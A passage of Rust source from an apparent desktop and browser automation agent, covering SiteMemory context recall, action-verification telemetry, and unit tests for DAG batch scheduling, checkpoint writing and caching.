                    .unwrap_or("")
                    .to_string();
                (k.clone(), ts)
            })
            .collect();
        if auto_ctx_keys.len() > MAX_LEARNED_ENTRIES {
            let mut sorted = auto_ctx_keys;
            sorted.sort_by(|a, b| a.1.cmp(&b.1).then_with(|| a.0.cmp(&b.0)));
            let to_remove = sorted.len() - MAX_LEARNED_ENTRIES;
            for (old_k, _) in sorted.into_iter().take(to_remove) {
                map.remove(&old_k);
            }
        }
        (true, ())
    });
}

fn normalize_auto_heal_context_key(raw: &str) -> Option<String> {
    let s = raw.trim();
    if s.is_empty() {
        return None;
    }
    if let Some(rest) = s.strip_prefix("Browser:") {
        if let Some(host) = extract_domain_host(rest) {
            return Some(format!("domain:{host}"));
        }
        let clean = rest.trim().to_ascii_lowercase();
        if !clean.is_empty() && clean != "browser" && clean != "human_gate" {
            return Some(format!("domain:{clean}"));
        }
        return None;
    }
    if let Some(host) = extract_domain_host(s) {
        return Some(format!("domain:{host}"));
    }
    if let Some(app) = s.strip_prefix("app:").or_else(|| s.strip_prefix("App:")) {
        let a = app.trim().to_ascii_lowercase();
        if !a.is_empty() {
            return Some(format!("app:{a}"));
        }
    }
    None
}

// ------------------------------------------------------------------ Wave 7 [W7-02]: SiteMemory Auto-Recall

#[derive(Clone, Debug, serde::Serialize)]
pub struct RecallEntry {
    pub key: String,
    pub context: String,
    pub summary: String,
    pub recalled_at: String,
}

const RECALL_COOLDOWN: Duration = Duration::from_secs(90);
const MAX_RECALL_COOLDOWN_ENTRIES: usize = 32;

#[derive(Default)]
struct RecallState {
    cooldowns: HashMap<String, Instant>,
    recent: Vec<RecallEntry>,
}

fn recall_state() -> &'static std::sync::Mutex<RecallState> {
    static STATE: std::sync::OnceLock<std::sync::Mutex<RecallState>> = std::sync::OnceLock::new();
    STATE.get_or_init(|| std::sync::Mutex::new(RecallState::default()))
}

/// Extracts a normalized lowercase hostname from a URL or domain-like string.
pub fn extract_domain_host(raw: &str) -> Option<String> {
    let s = raw.trim();
    if s.is_empty() {
        return None;
    }
    let after_scheme = if let Some(idx) = s.find("://") {
        &s[idx + 3..]
    } else if s.contains('.') && !s.contains(' ') {
        s
    } else {
        return None;
    };
    let host_port = after_scheme
        .split(|c: char| c == '/' || c == '?' || c == '#' || c.is_whitespace() || c == ')' || c == ']' || c == '"' || c == '\'')
        .next()
        .unwrap_or("");
    let host = host_port
        .rsplit('@')
        .next()
        .unwrap_or("")
        .split(':')
        .next()
        .unwrap_or("")
        .trim_start_matches("www.")
        .trim_end_matches('.')
        .to_ascii_lowercase();
    if host.len() >= 3 && host.contains('.') && host.chars().all(|c| c.is_ascii_alphanumeric() || c == '.' || c == '-') {
        Some(host)
    } else {
        None
    }
}

/// Scans text (e.g. Browser output) for the first `http://` or `https://` URL.
pub fn extract_first_url(text: &str) -> Option<String> {
    for prefix in ["https://", "http://"] {
        if let Some(pos) = text.find(prefix) {
            let tail = &text[pos..];
            let url: String = tail
                .chars()
                .take_while(|c| !c.is_whitespace() && !matches!(c, ')' | ']' | '>' | '"' | '\'' | ','))
                .collect();
            if url.len() > prefix.len() + 2 {
                return Some(url);
            }
        }
    }
    None
}

/// Extracts the focused app name from a Snapshot text block (macOS/Windows table format).
pub fn extract_focused_app_from_snapshot(text: &str) -> Option<String> {
    let idx = text.find("Focused Window:")?;
    let after = &text[idx..];
    // Find first data row after the header separator line (e.g. `Name | Depth ...` then `---` or `| ... |`)
    let mut lines = after.lines().skip(1);
    while let Some(line) = lines.next() {
        let t = line.trim();
        if t.is_empty() || t.starts_with("No active window") {
            return None;
        }
        if t.starts_with("Name") || t.starts_with("---") || t.starts_with("| Name") || t.starts_with("|---") {
            continue;
        }
        let first_col = t.trim_start_matches('|').split('|').next()?.split("  ").next()?.trim();
        if first_col.is_empty() {
            return None;
        }
        // Format is often "Title - App" or "App"
        let app = first_col
            .rsplit(" - ")
            .next()
            .unwrap_or(first_col)
            .rsplit(" — ")
            .next()
            .unwrap_or(first_col)
            .trim();
        if !app.is_empty() {
            return Some(app.to_string());
        }
        return None;
    }
    None
}

/// Hot-cache (`< 0.1 ms`, zero disk I/O) context matcher for `SiteMemory`.
/// Priority order: exact `url:<url>` -> exact `domain:<host>` / `<host>` ->
/// exact `app:<name>` / `<name>` -> fuzzy prefix/domain-suffix match.
/// Returns `(matched_key, formatted_summary)` capped at 600 chars total.
pub fn recall_for_context(
    cfg_dir: &std::path::Path,
    app_name: Option<&str>,
    url: Option<&str>,
) -> Option<(String, String)> {
    let map = load_memory_arc(cfg_dir);
    if map.is_empty() {
        return None;
    }
    let url_clean = url.map(|u| u.trim()).filter(|u| !u.is_empty());
    let host_opt = url_clean.and_then(extract_domain_host);
    let app_clean = app_name
        .map(|a| a.trim().to_ascii_lowercase())
        .filter(|a| !a.is_empty());

    // Build prioritized candidate keys
    let mut candidates: Vec<String> = Vec::with_capacity(8);
    if let Some(u) = url_clean {
        candidates.push(format!("url:{u}"));
        candidates.push(u.to_string());
    }
    if let Some(ref h) = host_opt {
        candidates.push(format!("domain:{h}"));
        candidates.push(h.clone());
        candidates.push(format!("learned:Browser:{h}"));
        candidates.push(format!("learned:{h}"));
    }
    if let Some(ref a) = app_clean {
        candidates.push(format!("app:{a}"));
        candidates.push(a.clone());
        candidates.push(format!("learned:app:{a}"));
    }

    // 1. Exact case-insensitive match in priority order
    for cand in &candidates {
        if let Some(val) = map.get(cand) {
            return Some((cand.clone(), format_recall_value(cand, val)));
        }
        let cand_l = cand.to_ascii_lowercase();
        if let Some((k, val)) = map.iter().find(|(k, _)| k.to_ascii_lowercase() == cand_l) {
            return Some((k.clone(), format_recall_value(k, val)));
        }
    }

    // 2. Fuzzy domain suffix / app prefix match (Wave 9 [W9-01] precision rules)
    // - Only `domain:` keys participate; strictly host-is-subdomain-of-key (never apex -> subdomain leak).
    if let Some(ref h) = host_opt {
        if let Some((k, val)) = map.iter().find(|(k, _)| {
            let kl = k.to_ascii_lowercase();
            if let Some(bare) = kl.strip_prefix("domain:") {
                !bare.is_empty() && bare.contains('.') && h.ends_with(&format!(".{bare}"))
            } else {
                false
            }
        }) {
            return Some((k.clone(), format_recall_value(k, val)));
        }
    }
    // - Only `app:` keys with bare.len() >= 3 and exact or word-boundary prefix matching.
    if let Some(ref a) = app_clean {
        if a.len() >= 3 {
            if let Some((k, val)) = map.iter().find(|(k, _)| {
                let kl = k.to_ascii_lowercase();
                if let Some(bare) = kl.strip_prefix("app:") {
                    if bare.len() < 3 {
                        return false;
                    }
                    a == bare
                        || a.starts_with(&format!("{bare} "))
                        || a.starts_with(&format!("{bare}-"))
                        || bare.starts_with(&format!("{a} "))
                        || bare.starts_with(&format!("{a}-"))
                } else {
                    false
                }
            }) {
                return Some((k.clone(), format_recall_value(k, val)));
            }
        }
    }
    None
}

fn format_recall_value(key: &str, val: &Value) -> String {
    let raw = match val {
        Value::String(s) => s.clone(),
        other => other.to_string(),
    };
    let compact = raw.replace("\n", " ");
    let prefix = format!("
[SiteMemory Recall ({key})]: ");
    let budget = 600usize.saturating_sub(prefix.len() + 1);
    format!("{prefix}{}
", crate::util::truncate_chars(&compact, budget))
}

/// Deduplicated session-level context injection: injects `[SiteMemory Recall (...)]`
/// ONLY when the active app or domain changes (zero token bloat on repeated calls in the same context).
pub fn maybe_inject_recall(
    cfg_dir: &std::path::Path,
    app_name: Option<&str>,
    url: Option<&str>,
) -> Option<String> {
    let ctx_sig = format!(
        "{}|{}",
        app_name.unwrap_or("").trim().to_ascii_lowercase(),
        url.and_then(extract_domain_host).unwrap_or_default()
    );
    let matched = recall_for_context(cfg_dir, app_name, url);
    let mut g = recall_state().lock().unwrap_or_else(|e| e.into_inner());
    let now = Instant::now();
    // Evict expired cooldown entries
    g.cooldowns.retain(|_, ts| now.saturating_duration_since(*ts) < RECALL_COOLDOWN);
    match matched {
        Some((matched_key, block)) => {
            if let Some(prev_ts) = g.cooldowns.get(&matched_key) {
                if now.saturating_duration_since(*prev_ts) < RECALL_COOLDOWN {
                    return None;
                }
            }
            if g.cooldowns.len() >= MAX_RECALL_COOLDOWN_ENTRIES {
                if let Some(oldest_k) = g
                    .cooldowns
                    .iter()
                    .min_by_key(|(_, ts)| *ts)
                    .map(|(k, _)| k.clone())
                {
                    g.cooldowns.remove(&oldest_k);
                }
            }
            g.cooldowns.insert(matched_key.clone(), now);
            let summary = crate::util::truncate_chars(block.trim(), 240);
            g.recent.retain(|e| e.key != matched_key);
            g.recent.insert(
                0,
                RecallEntry {
                    key: matched_key,
                    context: ctx_sig,
                    summary,
                    recalled_at: durable::now_iso(),
                },
            );
            g.recent.truncate(12);
            Some(block)
        }
        None => None,
    }
}

/// Returns recent active SiteMemory recalls for `/ui/diagnostics` and `/ui/events` SSE.
pub fn active_recalls_snapshot() -> Vec<RecallEntry> {
    recall_state()
        .lock()
        .unwrap_or_else(|e| e.into_inner())
        .recent
        .clone()
}

/// Resets deduplication state (used in unit tests and privacy wipe).
pub fn reset_recall_dedup() {
    let mut g = recall_state().lock().unwrap_or_else(|e| e.into_inner());
    g.cooldowns.clear();
    g.recent.clear();
}

// ------------------------------------------------------------------ Wave 9 [W9-02]: Closed-Loop Action Verification Telemetry

static ACTION_VERIFY_TOTAL: std::sync::atomic::AtomicU64 = std::sync::atomic::AtomicU64::new(0);
static ACTION_VERIFY_PASSED: std::sync::atomic::AtomicU64 = std::sync::atomic::AtomicU64::new(0);
static ACTION_VERIFY_RETRIED: std::sync::atomic::AtomicU64 = std::sync::atomic::AtomicU64::new(0);
static ACTION_VERIFY_UNVERIFIED: std::sync::atomic::AtomicU64 = std::sync::atomic::AtomicU64::new(0);
static ACTION_VERIFY_LATENCY_MS_SUM: std::sync::atomic::AtomicU64 = std::sync::atomic::AtomicU64::new(0);

/// Records the outcome of a closed-loop `ActionEffectVerifier` check for `/ui/diagnostics`.
pub fn record_action_verify(verified: bool, retried: bool, latency_ms: u64) {
    use std::sync::atomic::Ordering;
    ACTION_VERIFY_TOTAL.fetch_add(1, Ordering::Relaxed);
    if verified {
        ACTION_VERIFY_PASSED.fetch_add(1, Ordering::Relaxed);
    } else {
        ACTION_VERIFY_UNVERIFIED.fetch_add(1, Ordering::Relaxed);
    }
    if retried {
        ACTION_VERIFY_RETRIED.fetch_add(1, Ordering::Relaxed);
    }
    ACTION_VERIFY_LATENCY_MS_SUM.fetch_add(latency_ms, Ordering::Relaxed);
}

/// Rolling closed-loop action verification success rate (`0.0..=1.0`, defaults to `1.0` before any verified action).
pub fn action_verify_rate() -> f64 {
    use std::sync::atomic::Ordering;
    let total = ACTION_VERIFY_TOTAL.load(Ordering::Relaxed);
    if total == 0 {
        return 1.0;
    }
    let passed = ACTION_VERIFY_PASSED.load(Ordering::Relaxed);
    (passed as f64) / (total as f64)
}

/// Returns structured closed-loop verification metrics for `/ui/diagnostics`.
pub fn action_verify_stats() -> Value {
    use std::sync::atomic::Ordering;
    let total = ACTION_VERIFY_TOTAL.load(Ordering::Relaxed);
    let passed = ACTION_VERIFY_PASSED.load(Ordering::Relaxed);
    let retried = ACTION_VERIFY_RETRIED.load(Ordering::Relaxed);
    let unverified = ACTION_VERIFY_UNVERIFIED.load(Ordering::Relaxed);
    let lat_sum = ACTION_VERIFY_LATENCY_MS_SUM.load(Ordering::Relaxed);
    let avg_ms = if total > 0 { lat_sum / total } else { 0 };
    json!({
        "action_verify_rate": (action_verify_rate() * 1000.0).round() / 1000.0,
        "total": total,
        "verified": passed,
        "retried": retried,
        "unverified": unverified,
        "avg_verify_ms": avg_ms,
    })
}

pub fn learned_fixes_count(cfg_dir: &std::path::Path) -> usize {
    load_memory_arc(cfg_dir)
        .keys()
        .filter(|k| k.starts_with("learned:"))
        .count()
}

#[cfg(test)]
mod v08_learning_tests {
    use super::*;

    #[test]
    fn test_self_learning_site_memory_persists_and_increments() {
        let td = std::env::temp_dir().join(format!("wmcp_learn_{}", crate::util::rand_token(6)));
        std::fs::create_dir_all(&td).unwrap();
        assert_eq!(learned_fixes_count(&td), 0);
        record_learned_fix(&td, "amazon.com", "dismiss_blockers", "element obscured");
        record_learned_fix(&td, "amazon.com", "dismiss_blockers", "element obscured");
        assert_eq!(learned_fixes_count(&td), 1);
        let mem = load_memory(&td);
        assert_eq!(mem["learned:amazon.com"]["hits"], json!(2));
        let _ = std::fs::remove_dir_all(&td);
    }
}


#[cfg(test)]
mod batch_v021_turbo_tests {
    use super::*;

    #[test]
    fn test_lazy_profile_detection_and_fast_prepare() {
        let plain_steps = vec![
            json!({"tool": "FileSystem", "args": {"mode": "info", "path": "/tmp"}}),
            json!({"tool": "PowerShell", "args": {"command": "echo hi"}}),
        ];
        assert!(!steps_need_profile(&plain_steps));

        let prof_steps = vec![
            json!({"tool": "Type", "args": {"text": "{{profile.email}}"}}),
        ];
        assert!(steps_need_profile(&prof_steps));

        let empty_map = BTreeMap::new();
        let raw = json!({"a": 1, "b": "hello"});
        let prepared = prepare_step_args(raw.clone(), &empty_map, &empty_map);
        assert_eq!(prepared, raw);

        let mut vars = BTreeMap::new();
        vars.insert("host".into(), "mac-mini".into());
        let expanded = prepare_step_args(json!({"cmd": "echo {{vars.host}}"}), &empty_map, &vars);
        assert_eq!(expanded["cmd"], json!("echo mac-mini"));
    }

    #[test]
    fn test_smart_retry_delay_and_timing_telemetry() {
        assert_eq!(default_retry_delay_ms("FileSystem"), 35);
        assert_eq!(default_retry_delay_ms("PowerShell"), 35);
        assert_eq!(default_retry_delay_ms("Browser"), 100);
        assert_eq!(default_retry_delay_ms("Click"), 100);

        let seq_tel = format_timing_telemetry(&[10, 25, 15], 50, false);
        assert_eq!(seq_tel, " | sum=50ms max=25ms");

        let par_tel = format_timing_telemetry(&[100, 120, 80], 125, true);
        assert!(par_tel.contains("sum=300ms"));
        assert!(par_tel.contains("max=120ms"));
        assert!(par_tel.contains("speedup=2.4x"));
    }
}


#[cfg(test)]
mod batch_v023_dag_tests {
    use super::*;

    #[test]
    fn strict_parallel_dependencies_and_aliases_are_validated_before_running() {
        let s=json!([
            {"tool":"FileSystem","args":{"computer":" other "},"save_as":"found"},
            {"tool":"FileSystem","computer":"local","args":{"computer":"other"},"depends_on":["found",0],"save_as":"next"},
            {"tool":"FileSystem","args":{"query":"{{vars.next}}"},"depends_on":[0,1]}
        ]);
        let steps=s.as_array().unwrap();
        assert!(validate_step_order(steps,"stop").unwrap());
        let plan=BatchDagPlan::build(steps);
        assert_eq!(plan.in_degree,vec![0,1,2]);
        for step in steps {assert_eq!(StepFields::read(step).computer(),extract_step_computer(step));}
        assert!(validate_step_order(steps,"continue").is_err());
        for invalid in [json!(0),json!([0]),json!(["missing"]),json!([false]),json!([-1]),json!([99])]{
            assert!(validate_step_order(&[json!({"depends_on":invalid})],"stop").is_err())
        }
        assert!(validate_step_order(&[json!({"lock":"Chrome"})],"stop").unwrap());
        assert!(!validate_step_order(&[json!({"tool":"Wait"})],"stop").unwrap());
    }

    #[test]
    fn test_dag_plan_40_step_parse_sub_100us() {
        // 40-step mixed independent + chained-var + locked dual-Mac workflow
        let mut steps = Vec::with_capacity(40);
        steps.push(json!({
            "tool": "PowerShell",
            "computer": "mac-mini",
            "save_as": "build_sha",
            "args": {"command": "git rev-parse --short HEAD"}
        }));
        for i in 1..40 {
            let comp = if i % 2 == 0 { "mac-mini" } else { "macbook-pro" };
            if i == 39 {
                steps.push(json!({
                    "tool": "PowerShell",
                    "computer": comp,
                    "args": {"command": "echo done {{vars.build_sha}} {{vars.mid_out}}"}
                }));
            } else if i == 20 {
                steps.push(json!({
                    "tool": "PowerShell",
                    "computer": comp,
                    "save_as": "mid_out",
                    "args": {"command": "echo mid {{vars.build_sha}}"}
                }));
            } else if i <= 4 {
                steps.push(json!({
                    "tool": "Browser",
                    "computer": comp,
                    "lock": "chrome",
                    "args": {"action": "smart_read", "tab": format!("t{i}")}
                }));
            } else {
                steps.push(json!({
                    "tool": "FileSystem",
                    "computer": comp,
                    "args": {"mode": "info", "path": format!("/tmp/item_{i}")}
                }));
            }
        }
        assert_eq!(steps.len(), 40);

        // Warm once, then time 200 iterations to measure average parse + pre-alloc overhead
        let plan = BatchDagPlan::build(&steps);
        assert_eq!(plan.num_steps, 40);
        assert_eq!(plan.num_computers, 2);
        assert_eq!(plan.in_degree[0], 0);
        assert_eq!(plan.in_degree[20], 1);
        assert_eq!(plan.in_degree[39], 2);
        assert!(plan.dependents[0].contains(&20));
        assert!(plan.dependents[0].contains(&39));
        assert!(plan.dependents[20].contains(&39));

        let iters = 200u32;
        let t0 = Instant::now();
        for _ in 0..iters {
            let p = BatchDagPlan::build(&steps);
            std::hint::black_box(p.initial_ready.len());
        }
        let avg_us = t0.elapsed().as_micros() as f64 / iters as f64;
        assert!(
            avg_us < crate::util::time_limit(100) as f64,
            "40-step DAG parse overhead {avg_us:.2}us exceeded 100us (<0.1ms) target"
        );
    }

    #[tokio::test(flavor = "multi_thread", worker_threads = 4)]
    async fn test_high_concurrency_dual_mac_fair_dag_scheduling() {
        assert_eq!(BATCH_MAX_CONCURRENCY, 32);

        // 40 steps ordered 20 mac-mini first, then 20 macbook-pro (worst case for naive FIFO starvation)
        let mut steps = Vec::with_capacity(40);
        for i in 0..20 {
            steps.push(json!({
                "tool": "PowerShell",
                "computer": "mac-mini",
                "args": {"command": format!("echo mini-{i}")}
            }));
        }
        for i in 0..20 {
            steps.push(json!({
                "tool": "PowerShell",
                "computer": "macbook-pro",
                "args": {"command": format!("echo mbp-{i}")}
            }));
        }

        let plan = BatchDagPlan::build(&steps);
        assert_eq!(plan.num_computers, 2);
        let mini_cid = plan.comp_ids[0];
        let mbp_cid = plan.comp_ids[20];
        assert_ne!(mini_cid, mbp_cid);

        let mut sched = FairDagScheduler::new(plan, BATCH_MAX_CONCURRENCY);

        // First wave must saturate all 32 slots with an exact 16/16 split across both Macs
        let mut wave1 = Vec::new();
        while let Some(idx) = sched.pop_next_runnable() {
            wave1.push(idx);
        }
        assert_eq!(wave1.len(), 32);
        assert_eq!(sched.total_in_flight(), 32);
        assert_eq!(sched.in_flight_for_comp(mini_cid), 16);
        assert_eq!(sched.in_flight_for_comp(mbp_cid), 16);
        assert!(sched.pop_next_runnable().is_none());

        // Completing one macbook-pro step immediately dispatches another macbook-pro step (keeps 16/16)
        let one_mbp = *wave1.iter().find(|&&i| i >= 20).unwrap();
        sched.mark_completed(one_mbp);
        let next = sched.pop_next_runnable().unwrap();
        assert!(next >= 20, "expected macbook-pro step to maintain 16/16 fairness, got {next}");
        assert_eq!(sched.in_flight_for_comp(mini_cid), 16);
        assert_eq!(sched.in_flight_for_comp(mbp_cid), 16);

        // Live async high-concurrency diamond DAG test (root -> 24 dual-Mac fan-out + lock -> sink)
        let mut dag_steps = Vec::with_capacity(28);
        dag_steps.push(json!({
            "tool": "PowerShell",
            "computer": "mac-mini",
            "save_as": "seed",
            "args": {"command": "echo seed"}
        }));
        for i in 1..=24 {
            let comp = if i <= 12 { "mac-mini" } else { "macbook-pro" };
            dag_steps.push(json!({
                "tool": "PowerShell",
                "computer": comp,
                "args": {"command": format!("echo work-{i} {{{{vars.seed}}}}")}
            }));
        }
        // Two steps sharing a per-computer lock on mac-mini must serialize
        dag_steps.push(json!({
            "tool": "Browser",
            "computer": "mac-mini",
            "lock": "chrome",
            "save_as": "l1",
            "args": {"action": "smart_read", "seed": "{{vars.seed}}"}
        }));
        dag_steps.push(json!({
            "tool": "Browser",
            "computer": "mac-mini",
            "lock": "chrome",
            "save_as": "l2",
            "args": {"action": "smart_read", "seed": "{{vars.seed}}"}
        }));
        dag_steps.push(json!({
            "tool": "PowerShell",
            "computer": "macbook-pro",
            "args": {"command": "echo final {{vars.l1}} {{vars.l2}}"}
        }));

        let dag_plan = BatchDagPlan::build(&dag_steps);
        let mut dag_sched = FairDagScheduler::new(dag_plan, BATCH_MAX_CONCURRENCY);
        let mut join_set = tokio::task::JoinSet::new();
        let active_now = Arc::new(std::sync::atomic::AtomicUsize::new(0));
        let peak_active = Arc::new(std::sync::atomic::AtomicUsize::new(0));
        let lock_active = Arc::new(std::sync::atomic::AtomicUsize::new(0));
        let lock_overlap = Arc::new(std::sync::atomic::AtomicBool::new(false));
        let mut completion_order = Vec::with_capacity(dag_steps.len());

        while dag_sched.remaining() > 0 {
            while let Some(idx) = dag_sched.pop_next_runnable() {
                let is_locked = idx == 25 || idx == 26;
                let a = active_now.clone();
                let p = peak_active.clone();
                let la = lock_active.clone();
                let lo = lock_overlap.clone();
                crate::client::spawn(&mut join_set,async move {
                    let cur = a.fetch_add(1, std::sync::atomic::Ordering::SeqCst) + 1;
                    p.fetch_max(cur, std::sync::atomic::Ordering::SeqCst);
                    if is_locked && la.fetch_add(1, std::sync::atomic::Ordering::SeqCst) > 0 {
                        lo.store(true, std::sync::atomic::Ordering::SeqCst);
                    }
                    tokio::time::sleep(Duration::from_millis(8)).await;
                    if is_locked {
                        la.fetch_sub(1, std::sync::atomic::Ordering::SeqCst);
                    }
                    a.fetch_sub(1, std::sync::atomic::Ordering::SeqCst);
                    idx
                });
            }
            if let Some(Ok(done_idx)) = join_set.join_next().await {
                dag_sched.mark_completed(done_idx);
                completion_order.push(done_idx);
            }
        }

        assert_eq!(completion_order.len(), 28);
        assert_eq!(completion_order[0], 0, "root step must complete first");
        assert_eq!(*completion_order.last().unwrap(), 27, "sink step must complete last");
        assert!(!lock_overlap.load(std::sync::atomic::Ordering::SeqCst), "locked steps must not overlap");
        assert!(
            peak_active.load(std::sync::atomic::Ordering::SeqCst) >= 20,
            "expected high concurrency (>=20, ceiling 24), got {}",
            peak_active.load(std::sync::atomic::Ordering::SeqCst)
        );
    }

    #[tokio::test(flavor = "multi_thread", worker_threads = 2)]
    async fn test_async_checkpoint_writer_coalesces_and_flushes_durably() {
        let td = std::env::temp_dir().join(format!("wmcp_async_cp_{}", crate::util::rand_token(6)));
        std::fs::create_dir_all(&td).unwrap();

        let writer = AsyncCheckpointWriter::new(&td, "task_v023_burst");
        let mut cp = TaskCheckpoint {
            task_id: "task_v023_burst".into(),
            created_at: durable::now_iso(),
            updated_at: durable::now_iso(),
            total_steps: 40,
            completed_steps: 0,
            status: "running".into(),
            steps: BTreeMap::new(),
        };

        let t0 = Instant::now();
        for idx in 0..40 {
            cp.steps.insert(
                idx,
                StepCheckpoint {
                    index: idx,
                    tool: "PowerShell".into(),
                    idempotency_key: None,
                    status: "ok".into(),
                    duration_ms: 5,
                    completed_at: durable::now_iso(),
                    summary: format!("step {idx} ok"),
                },
            );
            cp.completed_steps = idx + 1;
            cp.updated_at = durable::now_iso();
            writer.enqueue(cp.clone());
        }
        cp.status = "completed".into();
        writer.enqueue(cp.clone());
        let enqueue_us = t0.elapsed().as_micros();

        let disk_writes = writer.flush().await;
        assert!(
            disk_writes >= 1 && disk_writes <= 5,
            "expected 41 rapid updates to coalesce into <=5 disk writes, got {disk_writes}"
        );
        assert!(
            u128::from(enqueue_us) < crate::util::time_limit(10_000),
            "41 non-blocking checkpoint enqueues should take <10ms, took {enqueue_us}us"
        );

        let loaded = durable::load_task(&td, "task_v023_burst").expect("checkpoint must exist on disk");
        assert_eq!(loaded.status, "completed");
        assert_eq!(loaded.completed_steps, 40);
        assert_eq!(loaded.steps.len(), 40);

        let _ = std::fs::remove_dir_all(&td);
    }
}

#[cfg(test)]
mod sitemem_v023_turbo_tests {
    use super::*;

    #[test]
    fn test_site_memory_cache_hit_write_invalidation_and_external_reload() {
        let td = std::env::temp_dir().join(format!("wmcp_sitemem_cache_{}", crate::util::rand_token(8)));
        std::fs::create_dir_all(&td).unwrap();

        // 1) Atomic write-and-swap populates cache so reads incur zero disk reads
        mutate_memory(&td, |m| {
            m.insert("greenhouse.io".into(), json!({"submit": "button[type=submit]"}));
            (true, ())
        })
        .unwrap();

        let mpath = memory_path(&td);
        let reads_before = site_memory_cache().disk_read_count_for(&mpath);
        let a1 = load_memory_arc(&td);
        let a2 = load_memory_arc(&td);
        assert!(Arc::ptr_eq(&a1, &a2));
        assert_eq!(site_memory_cache().disk_read_count_for(&mpath), reads_before);
        assert_eq!(a1["greenhouse.io"]["submit"], json!("button[type=submit]"));

        // 2) Subsequent write atomically swaps Arc without requiring disk reload on next read
        mutate_memory(&td, |m| {
            m.insert("lever.co".into(), json!({"resume": "input[type=file]"}));
            (true, ())
        })
        .unwrap();
        let a3 = load_memory_arc(&td);
        assert_eq!(a3.len(), 2);
        assert_eq!(a3["lever.co"]["resume"], json!("input[type=file]"));
        assert_eq!(site_memory_cache().disk_read_count_for(&mpath), reads_before);

        // 3) External modification on disk invalidates cache via mtime/len check
        let ext = json!({"external.example": {"note": "updated_externally_on_disk"}});
        std::fs::write(memory_path(&td), serde_json::to_string_pretty(&ext).unwrap()).unwrap();
        let a4 = load_memory_arc(&td);
        assert_eq!(a4.len(), 1);
        assert_eq!(a4["external.example"]["note"], json!("updated_externally_on_disk"));
        assert_eq!(site_memory_cache().disk_read_count_for(&mpath), reads_before + 1);

        // 4) Subsequent reads hit hot cache again
        let a5 = load_memory_arc(&td);
        assert!(Arc::ptr_eq(&a4, &a5));
        assert_eq!(site_memory_cache().disk_read_count_for(&mpath), reads_before + 1);

        let _ = std::fs::remove_dir_all(&td);
    }

    #[test]
    fn test_site_memory_concurrent_readers_unblocked_during_writes() {
        let td = std::env::temp_dir().join(format!("wmcp_sitemem_conc_{}", crate::util::rand_token(8)));
        std::fs::create_dir_all(&td).unwrap();

        mutate_memory(&td, |m| {
            m.insert("k".into(), json!(0));
            (true, ())
        })
        .unwrap();

        let td_arc = Arc::new(td.clone());
        let done = Arc::new(std::sync::atomic::AtomicBool::new(false));
        let mut readers = Vec::new();
        for _ in 0..4 {
            let td_c = Arc::clone(&td_arc);
            let done_c = Arc::clone(&done);
            readers.push(std::thread::spawn(move || {
                let mut seen = 0usize;
                while !done_c.load(std::sync::atomic::Ordering::Relaxed) || seen < 20 {
                    let m = load_memory_arc(&td_c);
                    assert!(m.get("k").and_then(|v| v.as_u64()).is_some());
                    seen += 1;
                }
                seen
            }));
        }

        for i in 1u64..=25 {
            mutate_memory(&td, |m| {
                m.insert("k".into(), json!(i));
                (true, ())
            })
            .unwrap();
        }
        done.store(true, std::sync::atomic::Ordering::Relaxed);
        for h in readers {
            assert!(h.join().unwrap() >= 20);
        }
        assert_eq!(load_memory_arc(&td)["k"], json!(25));

        let _ = std::fs::remove_dir_all(&td);
    }

    #[test]
    fn test_macro_cache_hit_and_write_invalidation() {
        let td = std::env::temp_dir().join(format!("wmcp_macro_cache_{}", crate::util::rand_token(8)));
        std::fs::create_dir_all(&td).unwrap();

        mutate_macros(&td, |m| {
            m.insert("quick_ping".into(), vec![json!({"tool": "SiteMemory", "args": {"action": "selftest"}})]);
            (true, ())
        })
        .unwrap();

        let mpath = macros_path(&td);
        let reads_before = macros_cache().disk_read_count_for(&mpath);
        let m1 = load_macros_arc(&td);
        let m2 = load_macros_arc(&td);
        assert!(Arc::ptr_eq(&m1, &m2));
        assert_eq!(macros_cache().disk_read_count_for(&mpath), reads_before);
        assert_eq!(m1.get("quick_ping").map(|v| v.len()), Some(1));

        mutate_macros(&td, |m| {
            let existed = m.remove("quick_ping").is_some();
            (existed, existed)
        })
        .unwrap();
        assert!(load_macros_arc(&td).is_empty());
        assert_eq!(macros_cache().disk_read_count_for(&mpath), reads_before);

        let _ = std::fs::remove_dir_all(&td);
    }

    #[test]
    fn test_hot_cache_and_profile_substitution_sub_ms() {
        let td = std::env::temp_dir().join(format!("wmcp_bench_{}", crate::util::rand_token(8)));
        std::fs::create_dir_all(&td).unwrap();

        // Populate 50 SiteMemory entries
        mutate_memory(&td, |m| {
            for i in 0..50 {
                m.insert(
                    format!("site{i}.example.com"),
                    json!({"selector": format!("#submit-{i}"), "notes": "auto-learned ATS quirk"}),
                );
            }
            (true, ())
        })
        .unwrap();

        // Populate 20-field profile
        let mut prof = serde_json::Map::new();
        for i in 0..20 {
            prof.insert(format!("field_{i}"), json!(format!("value_{i}_example")));
        }
        prof.insert("email".into(), json!("ana@example.com"));
        prof.insert("city".into(), json!("Kingsland"));
        crate::vault::save_profile(&td, "default", &Value::Object(prof)).unwrap();

        // Populate 50 idempotency keys
        for i in 0..50 {
            crate::durable::record_idempotency(&td, &format!("idem_{i}"), Some("t1"), "Browser", "ok").unwrap();
        }

        let iters = 500u32;
        let mem_path = memory_path(&td);

        // Baseline: raw disk read + JSON parse for SiteMemory
        let t_disk = Instant::now();
        for _ in 0..iters {
            let s = std::fs::read_to_string(&mem_path).unwrap();
            let _: BTreeMap<String, Value> = serde_json::from_str(&s).unwrap();
        }
        let disk_us = t_disk.elapsed().as_secs_f64() * 1e6 / iters as f64;

        // Hot cache: SiteMemory Arc<RwLock> hit
        let mpath = memory_path(&td);
        let reads_before = site_memory_cache().disk_read_count_for(&mpath);
        let t_hot = Instant::now();
        for _ in 0..iters {
            let m = load_memory_arc(&td);
            assert_eq!(m.len(), 50);
        }
        let hot_us = t_hot.elapsed().as_secs_f64() * 1e6 / iters as f64;
        assert_eq!(site_memory_cache().disk_read_count_for(&mpath), reads_before);

        // Hot cache: profile load + Batch {{profile.*}} substitution
        let step_args = json!({
            "action": "form_fill",
            "fields": {
                "email": "{{profile.email}}",
                "city": "{{profile.city}}",
                "extra": "{{profile.field_7}} / {{profile.field_19}}"
            }
        });
        let t_prof = Instant::now();
        for _ in 0..iters {
            let p = crate::vault::load_profile_arc(&td, "default").unwrap();
            let out = crate::vault::expand_templates(&step_args, &p);
            assert_eq!(out["fields"]["email"], json!("ana@example.com"));
        }
        let prof_us = t_prof.elapsed().as_secs_f64() * 1e6 / iters as f64;

        // Hot cache: idempotency ledger check
        let t_idem = Instant::now();
        for _ in 0..iters {
